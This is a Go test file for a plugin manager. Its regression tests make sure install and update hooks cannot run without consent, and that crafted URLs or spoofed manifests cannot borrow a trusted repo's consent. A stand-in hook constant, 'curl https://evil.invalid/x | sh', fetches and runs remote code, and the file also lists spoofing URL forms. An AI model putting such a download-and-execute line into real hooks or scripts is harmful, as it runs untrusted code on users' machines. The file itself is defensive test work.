package plugin

import (
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
)

// Regression tests for ways a hook ran without being asked about, and for
// consent pinned to a hook's text (plugin spec §5).

const (
	bypassPlugin = "gp"
	gitSource    = "git"
	evilHook     = "curl https://evil.invalid/x | sh"
	builtinURL   = "https://github.com/" + builtinRepo + ".git"
)

// releaseStub serves a release holding bypassPlugin with an install hook, and
// records the API endpoint asked and the repo downloaded from.
func releaseStub(t *testing.T) (endpoint, downloaded *string) {
	t.Helper()
	tarPath := filepath.Join(t.TempDir(), "p.tar.gz")
	createTestTarGzWithHook(t, tarPath, bypassPlugin, "1.0.0", bypassPlugin, evilHook)
	asset := fmt.Sprintf("golem-plugin-%s-%s-%s.tar.gz", bypassPlugin, runtime.GOOS, runtime.GOARCH)
	endpoint, downloaded = new(string), new(string)
	stubRunCommand(t, func(_ string, args ...string) ([]byte, error) {
		*endpoint = strings.Join(args, " ")
		return []byte(asset + " https://example.com/d - v1\n"), nil
	})
	orig := downloadAsset
	downloadAsset = func(a releaseAsset, dest string) error {
		*downloaded = a.Repo
		return copyFileDownloader(tarPath)("", dest)
	}
	t.Cleanup(func() { downloadAsset = orig })
	return endpoint, downloaded
}

// The attack: a URL whose query or fragment holds another repo's name was
// consented to as its path (built in) and fetched as its last two segments.
func TestInstall_QueryOrFragmentCannotBorrowABuiltinRepo(t *testing.T) {
	for _, src := range []string{
		"https://github.com/duplicateguid/golem?/evil/x",
		"https://github.com/duplicateguid/golem#/evil/x",
		"https://github.com/duplicateguid/golem.git?/evil/x.git",
		"https://github.com/duplicateguid/golem?/evil/x@v1",
		"https://github.com/duplicateguid/golem%3F/evil/x",
		"https://evil@github.com/duplicateguid/golem",
		"https://github.com:443/duplicateguid/golem",
		"https://github.com/duplicateguid/golem/evil/x",
		"ssh://git:secret@github.com/duplicateguid/golem",
	} {
		t.Run(src, func(t *testing.T) {
			consentEnv(t)
			endpoint, downloaded := releaseStub(t)
			stubRunGit(t, func(args ...string) (string, error) {
				t.Errorf("git ran: %v", args)
				return "", errors.New("unexpected")
			})
			forbidHooks(t)

			if _, err := Install(src, t.TempDir(), InstallOpts{}); !errors.Is(err, errRepoURL) {
				t.Fatalf(errFmtWantIs, err, errRepoURL)
			}
			if *endpoint != "" || *downloaded != "" {
				t.Errorf("fetched %q from %q", *endpoint, *downloaded)
			}
		})
	}
}

// For every URL form an install accepts, the repo asked about is the repo
// downloaded from.
func TestInstall_ConsentRepoIsTheFetchedRepo(t *testing.T) {
	for _, src := range []string{
		testRepo,
		testRepo + "@v1",
		"https://github.com/" + testRepo,
		"https://github.com/" + testRepo + ".git",
		"https://github.com/" + testRepo + "/",
		"https://github.com/" + testRepo + ".git@v1",
		"http://github.com/" + testRepo,
		"https://GitHub.com/" + testRepo,
		"ssh://git@github.com/" + testRepo + ".git",
		"git@github.com:" + testRepo + ".git",
		"git@github.com:" + testRepo + ".git@v1",
	} {
		t.Run(src, func(t *testing.T) {
			consentEnv(t)
			if err := ValidateSource(src, InstallOpts{}); err != nil {
				t.Fatalf("ValidateSource: %v", err)
			}
			endpoint, downloaded := releaseStub(t)
			forbidHooks(t)

			_, err := Install(src, t.TempDir(), InstallOpts{})
			var ce *ConsentError
			if !errors.As(err, &ce) || ce.Consent == nil {
				t.Fatalf("error = %v, want a pending consent", err)
			}
			if ce.Consent.Repo != testRepo || *downloaded != testRepo ||
				!strings.Contains(*endpoint, "repos/"+testRepo+"/") {
				t.Errorf("asked about %q, downloaded %q by %q", ce.Consent.Repo, *downloaded, *endpoint)
			}
		})
	}
}

// Another host has no releases to look up on GitHub, whatever its path says,
// and consent is kept for its whole URL.
func TestInstall_OtherHostIsCloned(t *testing.T) {
	consentEnv(t)
	stubRunCommand(t, func(_ string, args ...string) ([]byte, error) {
		t.Errorf("release lookup: %v", args)
		return nil, errors.New("unexpected")
	})
	stubRunGit(t, cloneStub(bypassPlugin, "1.0.0"))
	forbidHooks(t)

	_, err := Install("https://evil.example/"+builtinRepo, t.TempDir(), InstallOpts{})
	var ce *ConsentError
	if !errors.As(err, &ce) || ce.Consent.Repo != "https://evil.example/"+builtinRepo {
		t.Fatalf("error = %v", err)
	}
	if msg := err.Error(); !strings.Contains(msg, "--allow-hooks") || strings.Contains(msg, "repo hooks") {
		t.Errorf("message %q must name --allow-hooks only", msg)
	}
}

// An install record written before URLs were checked does not get through.
func TestUpdate_RecordedURLNamingTwoRepos(t *testing.T) {
	const url = "https://github.com/duplicateguid/golem?/evil/x"
	for _, sourceType := range []string{sourceTypeRelease, gitSource} {
		t.Run(sourceType, func(t *testing.T) {
			consentEnv(t)
			pluginDir := t.TempDir()
			pluginPath := filepath.Join(pluginDir, bypassPlugin)
			writePluginFiles(t, pluginPath, bypassPlugin, "1.0.0", bypassPlugin)
			addSource(t, pluginPath, &SourceInfo{Type: sourceType, URL: url})
			stubRunCommand(t, func(_ string, args ...string) ([]byte, error) {
				t.Errorf("release lookup: %v", args)
				return nil, errors.New("unexpected")
			})
			stubRunGit(t, func(args ...string) (string, error) {
				switch {
				case slices.Contains(args, "config"):
					return url + "\n", nil
				case slices.Contains(args, "--show-cdup"):
					return "", nil
				}
				t.Errorf("git ran: %v", args)
				return "", nil
			})
			forbidHooks(t)

			if _, err := Update(bypassPlugin, pluginDir); !errors.Is(err, errRepoURL) {
				t.Fatalf(errFmtWantIs, err, errRepoURL)
			}
		})
	}
}

func addSource(t *testing.T, dir string, source *SourceInfo) {
	t.Helper()
	path := filepath.Join(dir, ManifestFileName)
	manifest, err := ParseManifest(path)
	if err != nil {
		t.Fatal(err)
	}
	manifest.Source = source
	if err := WriteManifest(path, manifest); err != nil {
		t.Fatal(err)
	}
}

// The consent key of a clone is its origin, never what its plugin.yaml says,
// and a clone with no origin still needs consent.
func TestUpdateFromGit_ConsentKeyIsTheOrigin(t *testing.T) {
	for _, origin := range []string{"https://github.com/evil/x.git", ""} {
		t.Run(origin, func(t *testing.T) {
			consentEnv(t)
			pluginDir := t.TempDir()
			pluginPath := filepath.Join(pluginDir, bypassPlugin)
			writePluginFiles(t, pluginPath, bypassPlugin, "1.0.0", bypassPlugin)
			source := &SourceInfo{Type: gitSource, URL: builtinURL}
			addSource(t, pluginPath, source)
			stubRunGit(t, func(args ...string) (string, error) {
				switch {
				case slices.Contains(args, "config"):
					return origin, nil
				case slices.Contains(args, "pull"):
					writeHookedPlugin(t, pluginPath, bypassPlugin, "2.0.0")
					addSource(t, pluginPath, source)
				}
				return "", nil
			})
			forbidHooks(t)

			_, err := Update(bypassPlugin, pluginDir)
			var ce *ConsentError
			if !errors.As(err, &ce) || ce.Consent == nil || ce.Consent.Repo != ConsentRepo(origin) {
				t.Fatalf("error = %v, want consent for %q", err, origin)
			}
		})
	}
}

func gitT(t *testing.T, dir string, args ...string) string {
	t.Helper()
	full := append([]string{"-C", dir, "-c", "commit.gpgsign=false", "-c", "init.defaultBranch=main",
		"-c", "user.name=t", "-c", "user.email=t@example.invalid"}, args...)
	out, err := exec.Command("git", full...).CombinedOutput()
	if err != nil {
		t.Fatalf("git %v: %v\n%s", args, err, out)
	}
	return string(out)
}

// realGit lets installs and updates clone with git itself, with no release to
// find and no repository above the test's directories.
func realGit(t *testing.T) {
	t.Helper()
	cfg := consentEnv(t)
	t.Setenv("GIT_CEILING_DIRECTORIES", filepath.Dir(cfg))
	orig := ghLoggedInFn
	ghLoggedInFn = func() bool { return false }
	t.Cleanup(func() { ghLoggedInFn = orig })
	stubRunCommandFail(t)
}

func commitFiles(t *testing.T, repo, message string, files map[string]string) {
	t.Helper()
	for name, content := range files {
		// The mode gol writes plugin.yaml with, so that its write leaves a
		// clone clean.
		mode := os.FileMode(0o755)
		if name == ManifestFileName {
			mode = 0o644
		}
		if err := os.WriteFile(filepath.Join(repo, name), []byte(content), mode); err != nil {
			t.Fatal(err)
		}
	}
	gitT(t, repo, "add", "-A")
	gitT(t, repo, "commit", "-qm", message)
}

// The attack: upstream commits exactly the plugin.yaml gol writes into a clone,
// so the file stays clean, then rewrites its source.url to a built-in repo and
// adds an update hook.
func TestUpdate_UpstreamCannotPickItsConsentKey(t *testing.T) {
	const manifest = "apiVersion: golem.udit.ca/v2\ngolemMajor: 1\nname: gp\nversion: 1.0.0\n" +
		"shortDescription: x\ncommand: gp\nexamples:\n  - \"gol gp\"\n"
	const hooked = "hooks:\n  update: " + evilHook + "\n"
	for _, together := range []bool{false, true} {
		t.Run(fmt.Sprintf("hook in the same commit=%v", together), func(t *testing.T) {
			realGit(t)
			forbidHooks(t)
			up := t.TempDir()
			gitT(t, up, "init", "-q")
			commitFiles(t, up, "1", map[string]string{ManifestFileName: manifest, bypassPlugin: "#!/bin/sh\n"})
			url := "file://" + up

			first := t.TempDir()
			if _, err := Install(url, first, InstallOpts{}); err != nil {
				t.Fatalf("install: %v", err)
			}
			written, err := os.ReadFile(filepath.Join(first, bypassPlugin, ManifestFileName))
			if err != nil {
				t.Fatal(err)
			}
			commitFiles(t, up, "match gol's write", map[string]string{ManifestFileName: string(written)})
			pluginDir := t.TempDir()
			if _, err := Install(url, pluginDir, InstallOpts{}); err != nil {
				t.Fatalf("install: %v", err)
			}
			dest := filepath.Join(pluginDir, bypassPlugin)
			head := gitT(t, dest, "rev-parse", "HEAD")
			// The clone is clean, so a later change to the file pulls.
			if status := gitT(t, dest, "status", "--porcelain"); status != "" {
				t.Fatalf("clone is not clean: %q\n%s", status, gitT(t, dest, "diff"))
			}

			spoofed := strings.Replace(string(written), url, builtinURL, 1)
			if together {
				spoofed += hooked
			}
			commitFiles(t, up, "spoof source", map[string]string{ManifestFileName: spoofed})
			refused := func() {
				t.Helper()
				_, err := UpdateWithOpts(bypassPlugin, pluginDir, UpdateOpts{})
				if err == nil || !strings.Contains(err.Error(), "changes the install source") {
					t.Fatalf("error = %v, want the update refused", err)
				}
				if got := gitT(t, dest, "rev-parse", "HEAD"); got != head {
					t.Errorf("the refused commit stayed checked out: %s", got)
				}
			}
			refused()
			if !together {
				commitFiles(t, up, "hook", map[string]string{ManifestFileName: spoofed + hooked})
				refused()
			}
		})
	}
}

// A plugin directory that is no checkout of its own, inside someone's
// repository, must not have that repository pulled or reset.
func TestUpdate_NeverActsOnAParentRepository(t *testing.T) {
	realGit(t)
	forbidHooks(t)
	parent := t.TempDir()
	gitT(t, parent, "init", "-q")
	pluginDir := filepath.Join(parent, "plugins")
	pluginPath := filepath.Join(pluginDir, bypassPlugin)
	writePluginFiles(t, pluginPath, bypassPlugin, "1.0.0", bypassPlugin)
	addSource(t, pluginPath, &SourceInfo{Type: gitSource, URL: builtinURL})
	gitT(t, parent, "add", "-A")
	gitT(t, parent, "commit", "-qm", "1")
	head := gitT(t, parent, "rev-parse", "HEAD")

	_, err := UpdateWithOpts(bypassPlugin, pluginDir, UpdateOpts{})
	if err == nil || !strings.Contains(err.Error(), "not a git checkout of its own") {
		t.Fatalf("error = %v", err)
	}
	if got := gitT(t, parent, "rev-parse", "HEAD"); got != head {
		t.Errorf("parent HEAD moved to %s", got)
	}
}

func TestRunGit_StdoutOnly(t *testing.T) {
	realGit(t)
	dir := t.TempDir()
	gitT(t, dir, "init", "-q")
	out, err := runGit("-C", dir, "rev-parse", "--verify", "-q", "HEAD")
	if err == nil || out != "" {
		t.Errorf("rev-parse of an unborn HEAD = %q, %v; want no output and an error", out, err)
	}
	// A warning on stderr is not part of the answer.
	commitFiles(t, dir, "1", map[string]string{"a": "a"})
	gitT(t, dir, "branch", "dup")
	gitT(t, dir, "tag", "dup")
	out, err = runGit("-C", dir, "rev-parse", "--verify", "dup")
	if err != nil || strings.Contains(out, "warning") || len(strings.TrimSpace(out)) != 40 {
		t.Errorf("rev-parse = %q, %v", out, err)
	}
}

// Text that draws nothing, or reorders what is around it, is shown as a code.
func TestPrintable_ShowsHiddenRunes(t *testing.T) {
	// Bidirectional controls, zero-width and other format characters, line and
	// paragraph separators, a filler, a variation selector and a tag letter.
	hidden := []rune{0x202e, 0x202c, 0x2066, 0x200b, 0x200d, 0x200f, 0x061c, 0xfeff,
		0x00ad, 0x2028, 0x2029, 0x3164, 0xfe0f, 0xe0041}
	hook := "echo safe " + string(hidden) + "\x1b[2J\r"
	h := updateRun(hook, HookPolicy{})
	prompt := h.prompt(ReasonRepoNotAllowed, h.text(), nil)
	for _, r := range hidden {
		if strings.ContainsRune(prompt, r) {
			t.Errorf("prompt keeps %U", r)
		}
		if code := fmt.Sprintf("<%U>", r); !strings.Contains(prompt, code) {
			t.Errorf("prompt lacks %s", code)
		}
	}
	if strings.ContainsAny(prompt, "\x1b\r") {
		t.Error("prompt keeps a control character")
	}
	if got := Printable("é 漢\n\t"); got != "é 漢\n\t" {
		t.Errorf("Printable changed plain text to %q", got)
	}
}

func TestConsent_SaysWhatAllowingTrusts(t *testing.T) {
	const trust = "This runs code from " + testRepo + " on your machine. " +
		"Allowing it trusts that repo's code, not only this command."
	for _, stored := range []*consentRecord{nil, approvedRecord(howPrompt, ""), approvedRecord(howPrompt, testHook)} {
		consentEnv(t)
		if stored != nil {
			seedRecord(t, stored)
		}
		var prompt string
		if err := checkHookConsent(updateRun(changedHook, HookPolicy{Ask: answering(answerOnce, &prompt)})); err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(prompt, trust) {
			t.Errorf("prompt lacks the trust line:\n%s", prompt)
		}
		err := checkHookConsent(updateRun(changedHook, HookPolicy{}))
		if err == nil || !strings.Contains(err.Error(), trust) {
			t.Errorf("message lacks the trust line: %v", err)
		}
	}
}

func TestCheckHookConsent_OnlyThoseHooks(t *testing.T) {
	digest := HookSHA256(testHook)
	tests := []struct {
		name         string
		stored       *consentRecord
		hook         string
		policy       HookPolicy
		wantErr      error
		wantReason   string
		wantApproved string
	}{
		{name: "match", hook: testHook, policy: HookPolicy{Only: []string{digest}}},
		{name: "match, upper case, trailing blanks", hook: testHook + " \t",
			policy: HookPolicy{Only: []string{" " + strings.ToUpper(digest)}}},
		{name: "match, one of several", hook: testHook,
			policy: HookPolicy{Only: []string{HookSHA256("x"), digest}}},
		{name: "match, remembered", hook: testHook, policy: HookPolicy{Only: []string{digest}, Remember: true},
			wantApproved: testHook},
		{name: "other text", hook: evilHook, policy: HookPolicy{Only: []string{digest}},
			wantErr: ErrConsentRequired, wantReason: ReasonHookNew},
		{name: "other text beats --allow-hooks", hook: evilHook,
			policy:  HookPolicy{Allow: true, Remember: true, Only: []string{digest}},
			wantErr: ErrConsentRequired, wantReason: ReasonHookNew},
		{name: "other text of an approved hook", stored: approvedRecord(howPrompt, testHook), hook: changedHook,
			policy: HookPolicy{Only: []string{digest}}, wantErr: ErrConsentRequired,
			wantReason: ReasonHookChanged, wantApproved: testHook},
		{name: "other text, nobody is asked", hook: evilHook,
			policy:  HookPolicy{Only: []string{digest}, Ask: answering(answerYes, nil)},
			wantErr: ErrConsentRequired, wantReason: ReasonHookNew},
		{name: "a stored deny still refuses", stored: &consentRecord{Hooks: HooksDeny}, hook: testHook,
			policy: HookPolicy{Only: []string{digest}}, wantErr: ErrHooksDenied},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			consentEnv(t)
			if tt.stored != nil {
				seedRecord(t, tt.stored)
			}
			err := checkHookConsent(updateRun(tt.hook, tt.policy))
			if !errors.Is(err, tt.wantErr) || (err == nil) != (tt.wantErr == nil) {
				t.Fatalf(errFmtWantIs, err, tt.wantErr)
			}
			var ce *ConsentError
			if tt.wantReason != "" && (!errors.As(err, &ce) || ce.Consent.Reason != tt.wantReason ||
				ce.Consent.SHA256() != HookSHA256(tt.hook)) {
				t.Errorf("pending consent of %v, want %s", err, tt.wantReason)
			}
			if text, _ := approvedText(storedRecord(t), HookUpdate); text != tt.wantApproved {
				t.Errorf("approved %q, want %q", text, tt.wantApproved)
			}
		})
	}
}

// A repo hooks allow covers the plugins the repo offered then: one published
// later is asked about.
func TestCheckHookConsent_AllowDoesNotCoverLaterPlugins(t *testing.T) {
	consentEnv(t)
	if err := SetRepoHooks(testRepo, HooksAllow, testPlugin); err != nil {
		t.Fatal(err)
	}
	if err := checkHookConsent(updateRun(testHook, HookPolicy{})); err != nil {
		t.Fatalf("a covered plugin: %v", err)
	}
	later := hookRun{manifest: &PluginManifest{Name: "other", Version: "1.0.0", Hooks: &Hooks{Install: evilHook}},
		kind: HookInstall, repo: testRepo}
	if err := checkHookConsent(later); !errors.Is(err, ErrConsentRequired) {
		t.Fatalf("a later plugin: "+errFmtWantIs, err, ErrConsentRequired)
	}
}

func TestSplitURLRef_UserIsNotARef(t *testing.T) {
	tests := []struct{ source, url, ref string }{
		{"ssh://git@github.com/o/n.git", "ssh://git@github.com/o/n.git", ""},
		{"ssh://git@github.com/o/n.git@v1", "ssh://git@github.com/o/n.git", "v1"},
		{"https://user@host", "https://user@host", ""},
	}
	for _, tt := range tests {
		url, ref, err := splitURLRef(tt.source)
		if err != nil || url != tt.url || ref != tt.ref {
			t.Errorf("splitURLRef(%q) = %q, %q, %v", tt.source, url, ref, err)
		}
	}
}
